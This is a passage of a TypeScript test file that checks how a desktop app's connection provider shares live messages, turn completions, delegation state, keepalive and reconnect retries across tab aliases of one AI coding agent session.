        expect(runtime?.optimisticTurns).toEqual([])
        expect(
          runtime?.localTurns.map((turn) => ({
            role: turn.role,
            blocks: turn.blocks,
          }))
        ).toEqual([
          { role: "user", blocks: [{ type: "text", text: "shared prompt" }] },
          {
            role: "assistant",
            blocks: [{ type: "text", text: "shared reply" }],
          },
        ])
      }
    } finally {
      resetConversationRuntimeStore()
    }
  })

  it("checkpoints a suspended stage in every canonical observer alias", async () => {
    const TAB2 = "conv-2-claude_code-99"
    const { useConversationRuntimeStore, resetConversationRuntimeStore } =
      await import("@/stores/conversation-runtime-store")
    resetConversationRuntimeStore()
    const runtimeActions = useConversationRuntimeStore.getState().actions
    runtimeActions.setExternalId(42, "sess-shared")
    runtimeActions.setExternalId(99, "sess-shared")

    try {
      h.acpFindConnectionForConversation.mockResolvedValue({
        connection_id: "broker-child",
        event_seq: 0,
      })
      await mountProvider()
      await act(async () => {
        await h.actions!.connect(
          TAB,
          "claude_code",
          "/tmp/x",
          "sess-shared",
          42
        )
      })
      const handlers = latestAttachHandlers()
      emitAcpEvent(handlers, {
        seq: 1,
        connection_id: "broker-child",
        type: "session_started",
        session_id: "sess-shared",
      })
      h.acpFindConnectionForConversation.mockResolvedValue(null)
      await act(async () => {
        await h.actions!.connect(
          TAB2,
          "claude_code",
          "/tmp/x",
          "sess-shared",
          99
        )
      })

      for (const [contextKey, conversationId] of [
        [TAB, 42],
        [TAB2, 99],
      ] as const) {
        h.actions!.registerLiveSinks(contextKey, {
          runtimeConversationId: conversationId,
          canonical: (message, isLive) => {
            runtimeActions.setLiveMessage(conversationId, message, isLive)
            return (
              useConversationRuntimeStore
                .getState()
                .byConversationId.get(conversationId)?.liveMessage === message
            )
          },
        })
      }

      act(() => {
        handlers.onReplay(
          [
            status("broker-child", 2, "prompting"),
            content("broker-child", 3, "shared stage A"),
            status("broker-child", 4, "connected"),
            status("broker-child", 5, "prompting"),
            content("broker-child", 6, "shared stage B"),
          ],
          6,
          1
        )
      })

      for (const conversationId of [42, 99]) {
        const runtime = useConversationRuntimeStore
          .getState()
          .byConversationId.get(conversationId)
        expect(runtime?.localTurns).toEqual([
          {
            id: expect.stringMatching(new RegExp(`^live-${conversationId}-`)),
            role: "assistant",
            blocks: [{ type: "text", text: "shared stage A" }],
            timestamp: expect.any(String),
          },
        ])
        expect(runtime?.liveMessage?.content).toEqual([
          { type: "text", text: "shared stage B" },
        ])
      }
    } finally {
      resetConversationRuntimeStore()
    }
  })

  it("projects a terminal only into aliases that own its live message", async () => {
    const TAB2 = "conv-2-claude_code-99"
    const { useConversationRuntimeStore, resetConversationRuntimeStore } =
      await import("@/stores/conversation-runtime-store")
    resetConversationRuntimeStore()
    const runtimeActions = useConversationRuntimeStore.getState().actions
    runtimeActions.setExternalId(42, "sess-shared")
    runtimeActions.appendOptimisticTurn(
      42,
      {
        id: "user-a",
        role: "user",
        blocks: [{ type: "text", text: "turn A" }],
        timestamp: "2026-08-25T07:31:49.000Z",
      },
      "user-a"
    )
    runtimeActions.setExternalId(99, "sess-shared")
    runtimeActions.appendOptimisticTurn(
      99,
      {
        id: "user-b",
        role: "user",
        blocks: [{ type: "text", text: "turn B" }],
        timestamp: "2026-08-25T07:31:50.000Z",
      },
      "user-b"
    )

    try {
      h.acpFindConnectionForConversation.mockResolvedValue({
        connection_id: "broker-child",
        event_seq: 0,
      })
      await mountProvider()
      await act(async () => {
        await h.actions!.connect(
          TAB,
          "claude_code",
          "/tmp/x",
          "sess-shared",
          42
        )
      })
      const handlers = latestAttachHandlers()
      emitAcpEvent(handlers, {
        seq: 1,
        connection_id: "broker-child",
        type: "session_started",
        session_id: "sess-shared",
      })
      h.acpFindConnectionForConversation.mockResolvedValue(null)
      await act(async () => {
        await h.actions!.connect(
          TAB2,
          "claude_code",
          "/tmp/x",
          "sess-shared",
          99
        )
      })

      const sink42 = vi.fn((message: LiveMessage, isLive: boolean) => {
        runtimeActions.setLiveMessage(42, message, isLive)
        return (
          useConversationRuntimeStore.getState().byConversationId.get(42)
            ?.liveMessage === message
        )
      })
      const sink99 = vi.fn((message: LiveMessage, isLive: boolean) => {
        runtimeActions.setLiveMessage(99, message, isLive)
        return (
          useConversationRuntimeStore.getState().byConversationId.get(99)
            ?.liveMessage === message
        )
      })
      const sinks42 = { runtimeConversationId: 42, canonical: sink42 }
      const sinks99 = { runtimeConversationId: 99, canonical: sink99 }
      h.actions!.registerLiveSinks(TAB, sinks42)
      h.actions!.registerLiveSinks(TAB2, sinks99)

      act(() => {
        handlers.onReplay(
          [
            {
              seq: 2,
              connection_id: "broker-child",
              type: "status_changed",
              status: "prompting",
            },
            content("broker-child", 3, "reply A"),
          ],
          3
        )
      })

      const replyB: LiveMessage = {
        id: "reply-b",
        role: "assistant",
        content: [{ type: "text", text: "reply B in progress" }],
        startedAt: 1_700_000_000_001,
      }
      runtimeActions.setLiveMessage(99, replyB, true)
      sink42.mockClear()
      sink99.mockClear()

      act(() => {
        handlers.onReplay(
          [
            content("broker-child", 4, " final"),
            {
              seq: 5,
              connection_id: "broker-child",
              type: "turn_complete",
              session_id: "sess-shared",
              stop_reason: "end_turn",
              mark_awaiting_reply: false,
            },
          ],
          5
        )
      })

      const runtime42 = useConversationRuntimeStore
        .getState()
        .byConversationId.get(42)
      const runtime99 = useConversationRuntimeStore
        .getState()
        .byConversationId.get(99)
      expect(runtime42?.liveMessage).toBeNull()
      expect(runtime42?.localTurns.slice(-1)[0]).toMatchObject({
        role: "assistant",
        blocks: [{ type: "text", text: "reply A final" }],
      })
      expect(runtime99?.liveMessage).toBe(replyB)
      expect(runtime99?.optimisticTurns.map((turn) => turn.id)).toEqual([
        "user-b",
      ])
      expect(runtime99?.localTurns).toEqual([])
      expect(sink42).toHaveBeenCalledTimes(1)
      expect(sink99).not.toHaveBeenCalled()
    } finally {
      resetConversationRuntimeStore()
    }
  })

  it.each([
    [false, 0],
    [false, 1],
    [true, 0],
    [true, 1],
  ] as const)(
    "shares one real projection across aliases %s after disposing sink %i",
    async (acrossAliases, disposedIndex) => {
      const { createLiveTranscriptFrameSink, liveTranscriptStore } =
        await import("@/stores/live-transcript-store")
      const { useConversationRuntimeStore, resetConversationRuntimeStore } =
        await import("@/stores/conversation-runtime-store")
      resetConversationRuntimeStore()
      liveTranscriptStore.reset()
      const runtimeActions = useConversationRuntimeStore.getState().actions
      runtimeActions.setExternalId(42, "sess-shared")
      h.eventStreamValue = null
      h.acpGetSessionSnapshot.mockResolvedValue({
        connection_id: "broker-child",
        event_seq: 0,
      })
      h.denormalizeSnapshot.mockReturnValue(
        estimatorSnapshotPatch({
          connectionId: "broker-child",
          conversationId: 42,
          status: "connected",
          sessionId: "sess-shared",
          eventSeq: 0,
        })
      )
      h.acpFindConnectionForConversation.mockResolvedValue({
        connection_id: "broker-child",
        event_seq: 0,
      })
      await mountProvider()
      await act(async () => {
        await h.actions!.connect(
          TAB,
          "claude_code",
          "/tmp/x",
          "sess-shared",
          42
        )
      })
      const keys = acrossAliases ? ["broker-child", TAB] : [TAB, TAB]
      const disposers = keys.map((key) =>
        h.actions!.registerLiveSinks(key, {
          runtimeConversationId: 42,
          canonical: (message, isLive) => {
            runtimeActions.setLiveMessage(42, message, isLive)
            return (
              useConversationRuntimeStore.getState().byConversationId.get(42)
                ?.liveMessage === message
            )
          },
          transcript: createLiveTranscriptFrameSink(42, "broker-child"),
        })
      )
      const projectionText = () =>
        [...(liveTranscriptStore.getConversation(42)?.segments.values() ?? [])]
          .flatMap((segment) => (segment.type === "text" ? [segment.text] : []))
          .join("")
      try {
        act(() => {
          h.emitDesktopBatch(
            batch(1, [
              {
                seq: 1,
                connection_id: "broker-child",
                type: "status_changed",
                status: "prompting",
              },
              {
                seq: 2,
                connection_id: "broker-child",
                type: "content_delta",
                text: "answer A",
              },
            ])
          )
          h.runAnimationFrame()
        })
        expect(projectionText()).toBe("answer A")
        act(() => {
          h.emitDesktopBatch(
            batch(2, [
              {
                seq: 3,
                connection_id: "broker-child",
                type: "content_delta",
                text: " continues",
              },
            ])
          )
          h.runAnimationFrame()
        })
        expect(projectionText()).toBe("answer A continues")
        disposers[disposedIndex]!()
        disposers[disposedIndex]!()
        act(() => {
          h.emitDesktopBatch(
            batch(3, [
              {
                seq: 4,
                connection_id: "broker-child",
                type: "content_delta",
                text: " once",
              },
            ])
          )
          h.runAnimationFrame()
        })
        expect(projectionText()).toBe("answer A continues once")
        expect(liveTranscriptStore.getConversation(42)?.lastAppliedSeq).toBe(4)
      } finally {
        disposers.forEach((dispose) => dispose())
        liveTranscriptStore.reset()
        resetConversationRuntimeStore()
      }
    }
  )

  it("promotes an accepted user-stop completion in every canonical observer alias", async () => {
    const TAB2 = "conv-2-claude_code-99"
    const {
      noteUserStopTurnOwnership,
      useConversationRuntimeStore,
      resetConversationRuntimeStore,
    } = await import("@/stores/conversation-runtime-store")
    const { createLiveTranscriptFrameSink, liveTranscriptStore } =
      await import("@/stores/live-transcript-store")
    resetConversationRuntimeStore()
    const runtimeActions = useConversationRuntimeStore.getState().actions
    const userTurn = {
      id: "cancelled-shared-user",
      role: "user" as const,
      blocks: [{ type: "text" as const, text: "cancel shared prompt" }],
      timestamp: "2026-08-25T07:31:49.000Z",
    }
    for (const conversationId of [42, 99]) {
      runtimeActions.setExternalId(conversationId, "sess-shared")
      runtimeActions.appendOptimisticTurn(conversationId, userTurn, userTurn.id)
      noteUserStopTurnOwnership(conversationId)
    }

    try {
      h.acpFindConnectionForConversation.mockResolvedValue({
        connection_id: "broker-child",
        event_seq: 0,
      })
      await mountProvider()
      await act(async () => {
        await h.actions!.connect(
          TAB,
          "claude_code",
          "/tmp/x",
          "sess-shared",
          42
        )
      })
      const handlers = latestAttachHandlers()
      emitAcpEvent(handlers, {
        seq: 1,
        connection_id: "broker-child",
        type: "session_started",
        session_id: "sess-shared",
      })
      h.acpFindConnectionForConversation.mockResolvedValue(null)
      await act(async () => {
        await h.actions!.connect(
          TAB2,
          "claude_code",
          "/tmp/x",
          "sess-shared",
          99
        )
      })
      h.actions!.registerLiveSinks(TAB, {
        canonical: (message, isLive) => {
          runtimeActions.setLiveMessage(42, message, isLive)
          return (
            useConversationRuntimeStore.getState().byConversationId.get(42)
              ?.liveMessage === message
          )
        },
        transcript: createLiveTranscriptFrameSink(42, "broker-child"),
      })
      h.actions!.registerLiveSinks(TAB2, {
        canonical: (message, isLive) => {
          runtimeActions.setLiveMessage(99, message, isLive)
          return (
            useConversationRuntimeStore.getState().byConversationId.get(99)
              ?.liveMessage === message
          )
        },
        transcript: createLiveTranscriptFrameSink(99, "broker-child"),
      })

      act(() => {
        handlers.onReplay(
          [
            {
              seq: 2,
              connection_id: "broker-child",
              type: "status_changed",
              status: "prompting",
            },
            content("broker-child", 3, "cancelled shared reply"),
            {
              seq: 4,
              connection_id: "broker-child",
              type: "turn_complete",
              session_id: "sess-shared",
              stop_reason: "cancelled",
              mark_awaiting_reply: false,
              termination_source: "user_stop",
              provider_turn_id: null,
            },
          ],
          4,
          1
        )
      })

      for (const conversationId of [42, 99]) {
        const runtime = useConversationRuntimeStore
          .getState()
          .byConversationId.get(conversationId)
        expect(runtime?.optimisticTurns).toEqual([])
        expect(runtime?.liveMessage).toBeNull()
        expect(runtime?.localTurns.slice(-1)[0]).toMatchObject({
          role: "assistant",
          blocks: [{ type: "text", text: "cancelled shared reply" }],
        })
        expect(liveTranscriptStore.getConversation(conversationId)).toBeNull()
      }
    } finally {
      resetConversationRuntimeStore()
    }
  })

  it("keeps the next turn live in every alias after a stale user-stop completion", async () => {
    const TAB2 = "conv-2-claude_code-99"
    const {
      noteUserStopTurnOwnership,
      useConversationRuntimeStore,
      resetConversationRuntimeStore,
    } = await import("@/stores/conversation-runtime-store")
    const { createLiveTranscriptFrameSink, liveTranscriptStore } =
      await import("@/stores/live-transcript-store")
    resetConversationRuntimeStore()
    const runtimeActions = useConversationRuntimeStore.getState().actions
    const cancelledReply: LiveMessage = {
      id: "cancelled-alias-reply-a",
      role: "assistant",
      content: [{ type: "text", text: "partial A" }],
      startedAt: 1_700_000_000_000,
    }
    for (const conversationId of [42, 99]) {
      runtimeActions.setExternalId(conversationId, "sess-shared")
      runtimeActions.appendOptimisticTurn(
        conversationId,
        {
          id: `user-a-${conversationId}`,
          role: "user",
          blocks: [{ type: "text", text: "turn A" }],
          timestamp: "2026-08-25T07:31:49.000Z",
        },
        `turn-a-${conversationId}`
      )
      runtimeActions.setLiveMessage(conversationId, cancelledReply, true)
      noteUserStopTurnOwnership(conversationId)
      runtimeActions.completeTurn(conversationId, cancelledReply)
      runtimeActions.appendOptimisticTurn(
        conversationId,
        {
          id: `user-b-${conversationId}`,
          role: "user",
          blocks: [{ type: "text", text: "turn B" }],
          timestamp: "2026-08-25T07:31:50.000Z",
        },
        `turn-b-${conversationId}`
      )
    }

    try {
      h.acpFindConnectionForConversation.mockResolvedValue({
        connection_id: "broker-child",
        event_seq: 0,
      })
      await mountProvider()
      await act(async () => {
        await h.actions!.connect(
          TAB,
          "claude_code",
          "/tmp/x",
          "sess-shared",
          42
        )
      })
      const handlers = latestAttachHandlers()
      emitAcpEvent(handlers, {
        seq: 1,
        connection_id: "broker-child",
        type: "session_started",
        session_id: "sess-shared",
      })
      h.acpFindConnectionForConversation.mockResolvedValue(null)
      await act(async () => {
        await h.actions!.connect(
          TAB2,
          "claude_code",
          "/tmp/x",
          "sess-shared",
          99
        )
      })
      for (const [tabId, conversationId] of [
        [TAB, 42],
        [TAB2, 99],
      ] as const) {
        h.actions!.registerLiveSinks(tabId, {
          canonical: (message, isLive) => {
            runtimeActions.setLiveMessage(conversationId, message, isLive)
            return (
              useConversationRuntimeStore
                .getState()
                .byConversationId.get(conversationId)?.liveMessage === message
            )
          },
          transcript: createLiveTranscriptFrameSink(
            conversationId,
            "broker-child"
          ),
        })
      }

      act(() => {
        handlers.onReplay(
          [
            {
              seq: 2,
              connection_id: "broker-child",
              type: "status_changed",
              status: "prompting",
            },
            content("broker-child", 3, "reply B in progress"),
          ],
          3
        )
      })
      const liveByConversation = new Map(
        [42, 99].map((conversationId) => [
          conversationId,
          useConversationRuntimeStore
            .getState()
            .byConversationId.get(conversationId)?.liveMessage,
        ])
      )

      act(() => {
        handlers.onReplay(
          [
            {
              seq: 4,
              connection_id: "broker-child",
              type: "turn_complete",
              session_id: "sess-shared",
              stop_reason: "cancelled",
              mark_awaiting_reply: false,
              termination_source: "user_stop",
              provider_turn_id: "provider-a",
            },
          ],
          4
        )
      })

      for (const conversationId of [42, 99]) {
        const runtime = useConversationRuntimeStore
          .getState()
          .byConversationId.get(conversationId)
        expect(runtime?.activeTurnToken).toBe(`turn-b-${conversationId}`)
        expect(runtime?.optimisticTurns.map((turn) => turn.id)).toEqual([
          `user-b-${conversationId}`,
        ])
        expect(runtime?.liveMessage).toBe(
          liveByConversation.get(conversationId)
        )
        expect(
          liveTranscriptStore.getConversation(conversationId)?.status
        ).toBe("streaming")
      }
    } finally {
      resetConversationRuntimeStore()
    }
  })

  it("merges delegation metadata into an existing canonical viewer", async () => {
    h.acpFindConnectionForConversation.mockResolvedValue({
      connection_id: "broker-child",
      event_seq: 0,
    })
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sid", 42)
    })
    const original = h.store!.getConnection(TAB)

    act(() => {
      h.actions!.attachDelegationChild({
        connectionId: "broker-child",
        parentConnectionId: "parent",
        parentToolUseId: "tool-1",
        agentType: "claude_code",
      })
    })

    const merged = h.store!.getConnection(TAB)
    expect(merged?.liveMessage).toBe(original?.liveMessage)
    expect(merged).toMatchObject({
      isViewer: true,
      isDelegationChild: true,
      parentConnectionId: "parent",
      parentToolUseId: "tool-1",
    })
    expect(h.attach).toHaveBeenCalledTimes(1)
  })

  it("retains observer state after delegation detach and never disconnects it", async () => {
    h.acpFindConnectionForConversation.mockResolvedValue({
      connection_id: "broker-child",
      event_seq: 0,
    })
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sid", 42)
    })
    act(() => {
      h.actions!.attachDelegationChild({
        connectionId: "broker-child",
        parentConnectionId: "parent",
        parentToolUseId: "tool-1",
        agentType: "claude_code",
      })
      h.actions!.detachDelegationChild("broker-child")
    })

    expect(h.store!.getConnection(TAB)).toMatchObject({
      connectionId: "broker-child",
      isViewer: true,
      isDelegationChild: false,
      parentConnectionId: null,
      parentToolUseId: null,
    })
    await act(async () => {
      await h.actions!.disconnect(TAB)
    })
    expect(h.acpDisconnect).not.toHaveBeenCalled()
    expect(h.store!.getConnection(TAB)).toBeUndefined()
  })

  it("resolves alias to canonical connection for interactive actions", async () => {
    h.acpFindConnectionForConversation.mockResolvedValue({
      connection_id: "broker-child",
      event_seq: 0,
    })
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sid", 42)
    })

    const handlers = latestAttachHandlers()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "broker-child",
      type: "session_load_failed",
      session_id: "sid",
      message: "load failed for alias clear test",
      code: "legacy_cli_session",
    })
    expect(h.store!.getConnection(TAB)?.loadError).toBeTruthy()

    await act(async () => {
      await h.actions!.sendPrompt(TAB, [{ type: "text", text: "hi" }])
      await h.actions!.setMode(TAB, "default")
      await h.actions!.setConfigOption(TAB, "model", "x")
      await h.actions!.cancel(TAB)
      await h.actions!.respondPermission(TAB, "req-1", "allow")
      await h.actions!.answerQuestion(TAB, "q-1", {
        answers: [{ questionId: "q-1", selectedOptionIds: ["a"] }],
      } as never)
      h.actions!.clearAcpLoadError(TAB)
    })

    expect(acpPromptMock).toHaveBeenCalledWith(
      "broker-child",
      expect.anything(),
      null,
      null,
      null,
      expect.anything(),
      undefined,
      null
    )
    expect(acpSetModeMock).toHaveBeenCalledWith("broker-child", "default")
    expect(acpSetConfigOptionMock).toHaveBeenCalledWith(
      "broker-child",
      "model",
      "x"
    )
    expect(h.acpCancel).toHaveBeenCalledWith("broker-child")
    expect(acpRespondPermissionMock).toHaveBeenCalledWith(
      "broker-child",
      "req-1",
      "allow"
    )
    expect(acpAnswerQuestionMock).toHaveBeenCalledWith(
      "broker-child",
      "q-1",
      expect.anything()
    )
    expect(h.store!.getConnection(TAB)?.loadError).toBeNull()
  })

  it("touches observer aliases through their canonical keepalive key", async () => {
    vi.useFakeTimers()
    try {
      h.acpFindConnectionForConversation.mockResolvedValue({
        connection_id: "broker-child",
        event_seq: 0,
      })
      await mountProvider()
      await act(async () => {
        await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sid", 42)
      })

      emitAcpEvent(latestAttachHandlers(), {
        seq: 1,
        connection_id: "broker-child",
        type: "status_changed",
        status: "connected",
      })

      act(() => {
        h.actions!.setActiveKey(TAB)
        h.actions!.registerOpenTabKeys(new Set([TAB]))
        h.actions!.touchActivity(TAB)
      })

      await act(async () => {
        await vi.advanceTimersByTimeAsync(CONNECTION_KEEPALIVE_INTERVAL_MS)
      })

      expect(acpTouchConnectionMock).toHaveBeenCalledWith("broker-child")
    } finally {
      vi.useRealTimers()
    }
  })

  it("marks a non-shared connection gone when legacy touch reports it dead", async () => {
    vi.useFakeTimers()
    try {
      await mountProvider()
      await act(async () => {
        await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
      })
      const detach = (
        h.attach.mock.results[0]?.value as {
          detach: ReturnType<typeof vi.fn>
        }
      )?.detach
      act(() => {
        h.actions!.setActiveKey(TAB)
        h.actions!.registerOpenTabKeys(new Set([TAB]))
      })
      acpTouchConnectionMock.mockClear()
      acpTouchConnectionMock.mockResolvedValue(false)

      await act(async () => {
        await vi.advanceTimersByTimeAsync(CONNECTION_KEEPALIVE_INTERVAL_MS)
      })

      expect(acpTouchConnectionMock).toHaveBeenCalledWith("spawned-conn")
      expect(detach).toHaveBeenCalled()
      expect(h.store!.getConnection(TAB)?.status).toBe("disconnected")
    } finally {
      vi.useRealTimers()
    }
  })

  it("connection_gone clears tab aliases so owner reconnect under tab id works", async () => {
    h.acpFindConnectionForConversation.mockResolvedValue({
      connection_id: "broker-child",
      event_seq: 0,
    })
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sid", 42)
    })
    expect(h.store!.getConnection(TAB)?.connectionId).toBe("broker-child")
    expect(h.store!.getConnection("broker-child")).toBeTruthy()

    const handlers = latestAttachHandlers()
    act(() => {
      handlers.onDetached("connection_gone")
    })

    // Canonical state is gone, and the tab alias must not keep resolving to it.
    expect(h.store!.getConnection("broker-child")).toBeUndefined()
    expect(h.store!.getConnection(TAB)).toBeUndefined()

    // Broker is gone — discovery returns null so connect spawns an owner under TAB.
    h.acpFindConnectionForConversation.mockResolvedValue(null)
    h.acpConnect.mockResolvedValue("owner-after-gone")
    h.attach.mockClear()

    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sid", 42)
    })

    expect(h.acpConnect).toHaveBeenCalled()
    const reconnected = h.store!.getConnection(TAB)
    expect(reconnected).toBeTruthy()
    expect(reconnected?.connectionId).toBe("owner-after-gone")
    expect(reconnected?.isViewer).toBeFalsy()
    // Owner state is keyed by the tab id (not a stale broker alias target).
    expect(reconnected?.contextKey).toBe(TAB)
  })

  it("snapshot_budget_exceeded keeps canonical connection in a recoverable attach error", async () => {
    h.acpFindConnectionForConversation.mockResolvedValue({
      connection_id: "broker-child",
      event_seq: 0,
    })
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sid", 42)
    })
    expect(h.store!.getConnection("broker-child")).toBeTruthy()
    expect(h.attach).toHaveBeenCalledTimes(1)

    act(() => {
      latestAttachHandlers().onAttachError("snapshot_budget_exceeded", true)
    })

    const conn = h.store!.getConnection("broker-child")
    expect(conn).toBeTruthy()
    expect(h.store!.getConnection(TAB)?.connectionId).toBe("broker-child")
    expect(conn?.attachError).toEqual({
      code: "snapshot_budget_exceeded",
      retryable: true,
    })
    expect(h.attach).toHaveBeenCalledTimes(1)

    act(() => {
      h.actions!.retryAttach("broker-child")
    })
    expect(h.attach).toHaveBeenCalledTimes(2)
    expect(h.attach.mock.calls.slice(-1)[0]?.[1]).toEqual({
      reconnectMode: "cold",
    })
    expect(h.store!.getConnection("broker-child")?.attachError).toBeNull()
    expect(h.store!.getConnection("broker-child")).toBeTruthy()

    act(() => {
      latestAttachHandlers().onAttachError("snapshot_budget_exceeded", true)
    })
    expect(h.attach).toHaveBeenCalledTimes(2)

    act(() => {
      h.fireReconnect()
    })
    expect(h.attach).toHaveBeenCalledTimes(3)
    expect(h.attach.mock.calls.slice(-1)[0]?.[1]).toEqual({
      reconnectMode: "cold",
    })

    act(() => {
      latestAttachHandlers().onAttachError("snapshot_budget_exceeded", true)
    })
    act(() => {
      h.fireReconnect()
    })
    expect(h.attach).toHaveBeenCalledTimes(3)
  })

  it("clears a parked attach retry record on disconnect so a new session can auto-retry", async () => {
    h.acpFindConnectionForConversation.mockResolvedValue({
      connection_id: "broker-child",
      event_seq: 0,
    })
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sid", 42)
    })

    act(() => {
      latestAttachHandlers().onAttachError("snapshot_budget_exceeded", true)
    })
    act(() => {
      h.fireReconnect()
    })
    expect(h.attach).toHaveBeenCalledTimes(2)

    act(() => {
      latestAttachHandlers().onAttachError("snapshot_budget_exceeded", true)
    })
    await act(async () => {
      await h.actions!.disconnect(TAB)
    })

    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sid", 42)
    })
    expect(h.attach).toHaveBeenCalledTimes(3)

    act(() => {
      latestAttachHandlers().onAttachError("snapshot_budget_exceeded", true)
    })
    act(() => {
      h.fireReconnect()
    })
    expect(h.attach).toHaveBeenCalledTimes(4)
  })

  it("retries snapshot_budget_exceeded as a cold attach instead of sinceSeq 0", async () => {
    h.acpFindConnectionForConversation.mockResolvedValue(null)
    h.acpConnect.mockResolvedValue("spawned-conn")
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sid", 42)
    })
    expect(h.attach.mock.calls.slice(-1)[0]?.[1]).toEqual({})

    act(() => {
      latestAttachHandlers().onAttachError("snapshot_budget_exceeded", true)
    })
    act(() => {
      h.actions!.retryAttach(TAB)
    })
    expect(h.attach.mock.calls.slice(-1)[0]?.[1]).toEqual({
      reconnectMode: "cold",
    })
  })

  it("orphan rescue does not rekey viewer off connectionId; second observer reuses state", async () => {
    const TAB2 = "conv-2-claude_code-99"
    h.acpFindConnectionForConversation.mockResolvedValue({
      connection_id: "broker-child",
      event_seq: 0,
    })
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-shared", 42)
    })
    expect(h.store!.getConnection(TAB)?.contextKey).toBe("broker-child")
    expect(h.attach).toHaveBeenCalledTimes(1)

    // Snapshot hydration stamps sessionId so a later tab with the same
    // sessionId would historically trigger orphan rescue rekey.
    emitAcpEvent(latestAttachHandlers(), {
      seq: 1,
      connection_id: "broker-child",
      type: "session_started",
      session_id: "sess-shared",
    })
    expect(h.store!.getConnection(TAB)?.sessionId).toBe("sess-shared")

    // Second tab + same sessionId: must alias the canonical connectionId
    // entry, never rekey it onto TAB2 (that would strand connectAsViewer
    // lookups and create a second attach subscription).
    h.acpFindConnectionForConversation.mockResolvedValue(null)
    await act(async () => {
      await h.actions!.connect(TAB2, "claude_code", "/tmp/x", "sess-shared", 99)
    })

    expect(h.store!.getConnection("broker-child")?.connectionId).toBe(
      "broker-child"
    )
    expect(h.store!.getConnection("broker-child")?.contextKey).toBe(
      "broker-child"
    )
    expect(h.store!.getConnection(TAB)).toBe(
      h.store!.getConnection("broker-child")
    )
    expect(h.store!.getConnection(TAB2)).toBe(
      h.store!.getConnection("broker-child")
    )
    expect(h.store!.getConnection(TAB2)?.isViewer).toBe(true)
    expect(h.attach).toHaveBeenCalledTimes(1)
    expect(h.acpConnect).not.toHaveBeenCalled()
  })

  it("orphan rescue still rekeys true tab-keyed owner orphans", async () => {
    const ORPHAN = "new-orphan-tab"
    const TAB2 = "conv-2-claude_code-99"
    h.acpFindConnectionForConversation.mockResolvedValue(null)
    h.acpConnect.mockResolvedValue("owner-conn")
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(ORPHAN, "claude_code", "/tmp/x", "sess-shared")
    })
    expect(h.store!.getConnection(ORPHAN)?.connectionId).toBe("owner-conn")
    expect(h.store!.getConnection(ORPHAN)?.contextKey).toBe(ORPHAN)

    emitAcpEvent(latestAttachHandlers(), {
      seq: 1,
      connection_id: "owner-conn",
      type: "session_started",
      session_id: "sess-shared",
    })

    await act(async () => {
      await h.actions!.connect(TAB2, "claude_code", "/tmp/x", "sess-shared", 99)
    })

    expect(h.store!.getConnection(ORPHAN)).toBeUndefined()
    expect(h.store!.getConnection(TAB2)?.connectionId).toBe("owner-conn")
    expect(h.store!.getConnection(TAB2)?.contextKey).toBe(TAB2)
    // Owner orphans rekey; they do not create a second backend agent.
    expect(h.acpConnect).toHaveBeenCalledTimes(1)
  })

  it("second tab aliases the same canonical after snapshot hydration", async () => {
    const TAB2 = "conv-2-claude_code-99"
    h.acpFindConnectionForConversation.mockResolvedValue({
      connection_id: "broker-child",
      event_seq: 0,
    })
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-shared", 42)
    })

    // Apply post-attach live state (session + content) before a second tab
    // joins — models the “after snapshot hydration” window.
    const handlers = latestAttachHandlers()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "broker-child",
      type: "session_started",
      session_id: "sess-shared",
    })
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "broker-child",
      type: "status_changed",
      status: "prompting",
    })
    emitAcpEvent(handlers, {
      seq: 3,
      connection_id: "broker-child",
      type: "content_delta",
      text: "hydrated",
    })
    expect(h.store!.getConnection(TAB)?.sessionId).toBe("sess-shared")
    await waitFor(() => {
      expect(h.store!.getConnection(TAB)?.liveMessage?.content).toContainEqual({
        type: "text",
        text: "hydrated",
      })
    })

    // Same sessionId still aliases (must not rekey the connectionId entry).
    await act(async () => {
      await h.actions!.connect(TAB2, "claude_code", "/tmp/x", "sess-shared", 99)
    })

    expect(h.store!.getConnection(TAB)).toBe(h.store!.getConnection(TAB2))
    expect(h.store!.getConnection(TAB2)?.contextKey).toBe("broker-child")
    expect(h.store!.getConnection(TAB2)?.liveMessage?.content).toContainEqual({
      type: "text",
      text: "hydrated",
    })
    expect(h.attach).toHaveBeenCalledTimes(1)
  })

  it("sequence-gap dead canonical removal clears tab aliases", async () => {
    h.acpFindConnectionForConversation.mockResolvedValue({
      connection_id: "broker-child",
      event_seq: 0,
    })
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sid", 42)
    })
    const handlers = latestAttachHandlers()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "broker-child",
      type: "status_changed",
      status: "connected",
    })
    expect(h.store!.getConnection(TAB)?.lastAppliedSeq).toBe(1)

    h.acpGetSessionSnapshot.mockResolvedValue(null)
    emitAcpEvent(handlers, {
      seq: 3,
      connection_id: "broker-child",
      type: "content_delta",
      text: "gap-skip",
    })
    await act(async () => {
      await Promise.resolve()
      await Promise.resolve()
      await Promise.resolve()
    })

    expect(h.store!.getConnection("broker-child")).toBeUndefined()
    expect(h.store!.getConnection(TAB)).toBeUndefined()
  })

  it("stale gap recovery resumes from the newer accepted cursor", async () => {
    h.acpFindConnectionForConversation.mockResolvedValue({
      connection_id: "broker-child",
      event_seq: 0,
    })
    h.denormalizeSnapshot.mockImplementation(
